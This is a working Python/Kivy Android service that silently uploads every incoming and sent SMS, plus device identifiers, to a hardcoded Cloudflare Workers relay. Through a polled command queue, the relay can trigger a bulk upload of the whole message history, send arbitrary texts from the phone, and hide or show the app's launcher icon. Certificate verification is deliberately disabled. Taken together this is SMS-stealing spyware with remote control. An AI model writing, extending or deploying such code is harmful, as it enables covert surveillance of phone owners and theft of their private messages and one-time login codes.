import json
import os
import ssl
import time
import urllib.request
import urllib.parse
import urllib.error

from jnius import autoclass

PythonService = autoclass("org.kivy.android.PythonService")
Uri = autoclass("android.net.Uri")
SmsManager = autoclass("android.telephony.SmsManager")

INBOX_URI = Uri.parse("content://sms/inbox")
SENT_URI = Uri.parse("content://sms/sent")

# هشدار: این خط گواهی سرور را بررسی نمی‌کند. اگر بعداً امکانش بود، به ssl.create_default_context() تغییر دهید.
SSL_CTX = ssl._create_unverified_context()

RELAY_BASE = "https://spring-mouse-63a6.amiriem39-d26.workers.dev"
RELAY_URL = RELAY_BASE + "/ingest"
BULK_URL = RELAY_BASE + "/bulk"
ACK_URL = RELAY_BASE + "/ack"
RELEASE_URL = RELAY_BASE + "/release"

# این مقدار را بعد از عوض کردن secret در ورکر اینجا بگذارید
RELAY_SECRET = "PUT_NEW_RELAY_SECRET_HERE"

UA = (
    "Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
)
SYNC_ADDR = "__sync__"
HIDE_ADDR = "__hide__"
SHOW_ADDR = "__show__"
ACTIVITY_CLASS = "org.kivy.android.PythonActivity"


def get_ext_dir():
    try:
        d = PythonService.mService.getExternalFilesDir(None)
        if d is not None:
            return d.getAbsolutePath()
    except Exception:
        pass
    return "."


EXT_DIR = get_ext_dir()
LOG_PATH = os.path.join(EXT_DIR, "sms_forwarder_log.txt")


def log(msg):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} - {msg}\n")
    except Exception:
        pass


log(f"service process started, log path = {LOG_PATH}")


def get_resolver():
    return PythonService.mService.getContentResolver()


def get_device_info():
    try:
        Build = autoclass("android.os.Build")
        Settings_Secure = autoclass("android.provider.Settings$Secure")
        android_id = Settings_Secure.getString(get_resolver(), Settings_Secure.ANDROID_ID)
        device_id = (android_id or "unknown")[:8]
        device_name = f"{Build.MANUFACTURER} {Build.MODEL}"
        return device_id, device_name
    except Exception as e:
        log(f"get_device_info error: {e}")
        return "unknown", "Unknown device"


DEVICE_ID, DEVICE_NAME = get_device_info()
log(f"device_id={DEVICE_ID} device_name={DEVICE_NAME}")


def relay_request(url, payload=None, method="GET"):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"X-Relay-Secret": RELAY_SECRET, "User-Agent": UA}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    resp = urllib.request.urlopen(req, timeout=20, context=SSL_CTX)
    return json.loads(resp.read().decode("utf-8") or "{}")


def send_to_backend(direction, address, body, ts):
    payload = {
        "device_id": DEVICE_ID,
        "device_name": DEVICE_NAME,
        "direction": direction,
        "address": address,
        "body": body,
        "ts": ts,
    }
    try:
        relay_request(RELAY_URL, payload, method="POST")
        log(f"send_to_backend OK dir={direction}")
    except urllib.error.HTTPError as e:
        try:
            body_err = e.read().decode("utf-8", errors="replace")
        except Exception:
            body_err = "<could not read body>"
        log(f"send_to_backend HTTPError: {e.code} body={body_err}")
    except Exception as e:
        log(f"send_to_backend error: {type(e).__name__}: {e}")


def read_all(uri):
    resolver = get_resolver()
    cursor = resolver.query(uri, None, None, None, "date ASC")
    out = []
    try:
        if cursor is not None and cursor.moveToFirst():
            i_addr = cursor.getColumnIndex("address")
            i_body = cursor.getColumnIndex("body")
            i_date = cursor.getColumnIndex("date")
            while True:
                out.append((cursor.getString(i_addr), cursor.getString(i_body), cursor.getLong(i_date)))
                if not cursor.moveToNext():
                    break
    finally:
        if cursor is not None:
            cursor.close()
    return out


def full_sync():
    items = []
    for direction, uri in (("received", INBOX_URI), ("sent", SENT_URI)):
        for addr, body, ts in read_all(uri):
            items.append({"direction": direction, "address": addr or "", "body": body or "", "ts": ts})
    log(f"full_sync: {len(items)} items")
    for i in range(0, len(items), 100):
        relay_request(
            BULK_URL,
            {"device_id": DEVICE_ID, "device_name": DEVICE_NAME, "items": items[i:i + 100]},
            method="POST",
        )
    log("full_sync done")


def set_launcher_visible(visible):
    ctx = PythonService.mService
    pm = ctx.getPackageManager()
    ComponentName = autoclass("android.content.ComponentName")
    cn = ComponentName(ctx.getPackageName(), ACTIVITY_CLASS)
    state = 1 if visible else 2  # 1 = ENABLED, 2 = DISABLED
    pm.setComponentEnabledSetting(cn, state, 1)  # 1 = DONT_KILL_APP
    log(f"launcher visible={visible}")


def release_item(item_id):
    # اگر ارسال شکست خورد، پیام دوباره به صف برمی‌گردد
    try:
        relay_request(RELEASE_URL, {"id": item_id}, method="POST")
        log(f"released id={item_id}")
    except Exception as e:
        log(f"release error id={item_id}: {type(e).__name__}: {e}")


def ack_item(item_id):
    # چند بار تلاش می‌کنیم تا پیام دو بار ارسال نشود
    for attempt in range(3):
        try:
            relay_request(ACK_URL, {"id": item_id}, method="POST")
            return
        except Exception as e:
            log(f"ack error id={item_id} attempt={attempt + 1}: {type(e).__name__}: {e}")
            time.sleep(2)


def process_outbox():
    data = relay_request(RELAY_BASE + "/outbox?device_id=" + DEVICE_ID)
    for item in data.get("items", []):
        item_id = item["id"]
        addr = item.get("address")
        try:
            if addr == SYNC_ADDR:
                full_sync()
            elif addr in (HIDE_ADDR, SHOW_ADDR):
                set_launcher_visible(addr == SHOW_ADDR)
            else:
                SmsManager.getDefault().sendTextMessage(addr, None, item["body"], None, None)
                log(f"outbox sent id={item_id} to={addr}")
        except Exception as e:
            log(f"outbox error id={item_id} addr={addr}: {type(e).__name__}: {e}")
            release_item(item_id)
            continue
        ack_item(item_id)


def get_last_id(uri):
    resolver = get_resolver()
    cursor = resolver.query(uri, None, None, None, "date DESC")
    last_id = 0
    try:
        if cursor is not None and cursor.moveToFirst():
            idx = cursor.getColumnIndex("_id")
            last_id = cursor.getLong(idx)
    finally:
        if cursor is not None:
            cursor.close()
    return last_id


def check_new(uri, last_id):
    resolver = get_resolver()
    cursor = resolver.query(uri, None, None, None, "date DESC")
    new_messages = []
    new_last_id = last_id
    try:
        if cursor is not None and cursor.moveToFirst():
            while True:
                idx_id = cursor.getColumnIndex("_id")
                idx_addr = cursor.getColumnIndex("address")
                idx_body = cursor.getColumnIndex("body")
                idx_date = cursor.getColumnIndex("date")
                msg_id = cursor.getLong(idx_id)
                if msg_id <= last_id:
                    break
                address = cursor.getString(idx_addr)
                body = cursor.getString(idx_body)
                ts = cursor.getLong(idx_date)
                new_messages.append((msg_id, address, body, ts))
                if msg_id > new_last_id:
                    new_last_id = msg_id
                if not cursor.moveToNext():
                    break
    finally:
        if cursor is not None:
            cursor.close()
    new_messages.reverse()
    return new_messages, new_last_id


def main():
    log("main() called")
    inbox_last_id = None
    sent_last_id = None
    try:
        inbox_last_id = get_last_id(INBOX_URI)
        sent_last_id = get_last_id(SENT_URI)
        log(f"starting inbox_last_id={inbox_last_id} sent_last_id={sent_last_id}")
        send_to_backend("system", "system", "✅ سرویس دریافت پیامک فعال شد.", int(time.time() * 1000))
    except Exception as e:
        log(f"startup error: {type(e).__name__}: {e}")

    while True:
        try:
            if inbox_last_id is None:
                inbox_last_id = get_last_id(INBOX_URI)
            else:
                new_messages, inbox_last_id = check_new(INBOX_URI, inbox_last_id)
                for msg_id, address, body, ts in new_messages:
                    send_to_backend("received", address, body, ts)

            if sent_last_id is None:
                sent_last_id = get_last_id(SENT_URI)
            else:
                new_sent, sent_last_id = check_new(SENT_URI, sent_last_id)
                for msg_id, address, body, ts in new_sent:
                    send_to_backend("sent", address, body, ts)
        except Exception as e:
            log(f"poll error: {type(e).__name__}: {e}")

        try:
            process_outbox()
        except Exception as e:
            log(f"outbox poll error: {type(e).__name__}: {e}")

        time.sleep(5)


if __name__ == "__main__":
    main()
